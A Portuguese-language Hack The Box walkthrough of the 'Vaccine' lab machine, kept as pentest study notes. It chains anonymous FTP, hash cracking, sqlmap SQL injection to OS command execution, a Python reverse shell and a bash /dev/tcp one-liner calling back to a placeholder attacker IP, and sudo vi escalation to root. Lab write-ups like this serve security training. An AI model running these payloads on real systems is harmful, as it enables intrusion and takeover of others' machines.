# HTB – Vaccine (Starting Point, Tier 2)

Writeup / walkthrough da máquina **Vaccine**, do módulo *Starting Point* do Hack The Box.
Nível: **Muito Fácil** · Sistema: **Linux (Ubuntu)**

> ⚠️ As flags foram **redigidas** neste writeup. Elas são únicas para cada instância do HTB — rode os passos na sua própria máquina para obtê-las.

---

## 🧭 Visão geral do ataque

```
FTP anônimo → backup.zip (protegido por senha)
     ↓
Crack da senha do ZIP (John the Ripper + rockyou.txt)
     ↓
Código-fonte do site revela hash MD5 da senha do admin
     ↓
Login no painel web (dashboard de carros)
     ↓
SQL Injection no parâmetro `search` (PostgreSQL)
     ↓
RCE via sqlmap (--os-shell) usando COPY ... FROM PROGRAM
     ↓
Reverse shell (Python) como usuário `postgres`
     ↓
Senha do PostgreSQL encontrada em texto puro no dashboard.php
     ↓
sudo -l → postgres pode rodar /bin/vi como root
     ↓
GTFOBins (vi) → :!/bin/bash → root
```

---

## 🛠️ Ferramentas utilizadas

- `nmap` – escaneamento de portas
- `ftp` – cliente FTP
- `zip2john` + `john` – crack da senha do ZIP
- CrackStation / `john --format=raw-md5` – crack do hash MD5
- `sqlmap` – exploração de SQL Injection
- `nc` (netcat) – listener para reverse shell
- `python3` – payload de reverse shell
- `vi` + [GTFOBins](https://gtfobins.github.io/gtfobins/vi/#sudo) – escalada de privilégio

---

## 1. Reconhecimento (Nmap)

```bash
nmap -sC -sV -p- --min-rate=5000 10.129.X.X
```

**Portas abertas:**

| Porta | Serviço |
|------:|---------|
| 21    | FTP (login anônimo permitido) |
| 22    | SSH |
| 80    | HTTP (Apache 2.4.41) |

---

## 2. FTP anônimo

```bash
ftp 10.129.X.X
# Username: anonymous
# Password: (em branco)
ftp> ls
ftp> get backup.zip
ftp> bye
```

O arquivo `backup.zip` está protegido por senha.

---

## 3. Quebra da senha do ZIP

```bash
zip2john backup.zip > zip_hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt zip_hash.txt
john --show zip_hash.txt
```

**Senha encontrada:** `741852963`

```bash
unzip backup.zip
```

Isso revela o código-fonte do site (`index.php`, `style.css`, etc.).

---

## 4. Análise do código-fonte / crack do hash do admin

Dentro do `index.php`, há uma checagem de login com usuário e senha em **MD5**:

```php
if ($_POST['username'] === 'admin' && md5($_POST['password']) === "2cb42f8734ea607eefed3b70af13bbd3") {
    ...
}
```

Quebrando o hash (hashcat, john ou CrackStation):

```bash
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt
```

**Credenciais do painel web:**
- Usuário: `admin`
- Senha: `qwerty789`

---

## 5. Login no painel + descoberta da SQL Injection

Acesse `http://10.129.X.X/` e faça login com as credenciais acima.

O dashboard (`dashboard.php`) tem um campo de busca de carros que monta a query diretamente com o input do usuário:

```php
$q = "Select * from cars where name ilike '%". $_REQUEST["search"] ."%'";
```

Isso é uma **SQL Injection clássica** no parâmetro `search` (GET).

Capture o cookie de sessão (`PHPSESSID`) via DevTools (F12 → Network) para usar no `sqlmap`.

---

## 6. Exploração com sqlmap

```bash
sqlmap -u "http://10.129.X.X/dashboard.php?search=teste" \
  --cookie="PHPSESSID=<SEU_COOKIE>" \
  --batch --os-shell
```

O sqlmap identifica o banco como **PostgreSQL** e, como o usuário é DBA, consegue executar comandos no SO via `COPY ... FROM PROGRAM`:

```
os-shell> whoami
postgres
```

---

## 7. Reverse shell

No seu Kali:

```bash
nc -lvnp 4444
```

No `os-shell>` do sqlmap:

```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("SEU_IP_TUN0",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")' &
```

> 💡 **Dica:** o payload `bash -i >& /dev/tcp/IP/PORT 0>&1` nem sempre retorna de forma confiável quando executado através do `COPY FROM PROGRAM` do sqlmap — o payload em Python costuma ser mais estável nesse cenário.

Shell recebida como usuário **postgres**.

---

## 8. Flag de usuário

```bash
find / -name user.txt 2>/dev/null
cat /var/lib/postgresql/user.txt
```

---

## 9. Escalada de privilégio

### 9.1 Encontrando a senha do postgres

A senha do usuário `postgres` no sistema está em texto puro dentro do próprio código do dashboard:

```bash
cat /var/www/html/dashboard.php | grep password
```

```php
$conn = pg_connect("host=localhost port=5432 dbname=carsdb user=postgres password=P@s5w0rd!");
```

### 9.2 Verificando permissões sudo

```bash
export TERM=xterm
sudo -l
# senha: P@s5w0rd!
```

```
User postgres may run the following commands on vaccine:
    (ALL) /bin/vi /etc/postgresql/11/main/pg_hba.conf
```

### 9.3 Abuso do vi (GTFOBins)

```bash
sudo /bin/vi /etc/postgresql/11/main/pg_hba.conf
```

Dentro do vi, no modo normal (aperte `Esc` primeiro):

```
:!/bin/bash
```

Isso abre um shell como **root**.

> ⚠️ **Nota de ambiente:** reverse shells não têm um TTY completo, o que pode causar comportamento estranho no `vi` (erros de `terminfo`, caracteres "vazando" na tela). Setar `export TERM=xterm` (ou `vt100`) antes de rodar o `vi` resolve a maior parte desses problemas.

---

## 10. Flag de root

```bash
cat /root/root.txt
```

---

## 📚 Lições aprendidas / vulnerabilidades identificadas

1. **FTP anônimo habilitado** expondo um backup sensível do site
2. **Hashes fracos (MD5)** sem salt para senhas de usuário
3. **SQL Injection** por concatenação direta de input do usuário em queries
4. **Credenciais de banco de dados em texto puro** no código-fonte
5. **Regra de sudo perigosa**: permitir `vi` como root é equivalente a dar root completo (editores de texto conseguem spawnar shells)

---

## 🔗 Referências

- [HackTheBox – Starting Point](https://app.hackthebox.com/starting-point)
- [GTFOBins – vi](https://gtfobins.github.io/gtfobins/vi/#sudo)
- [sqlmap documentation](https://sqlmap.org)

---

*Writeup feito como parte dos meus estudos em pentest / segurança ofensiva.*
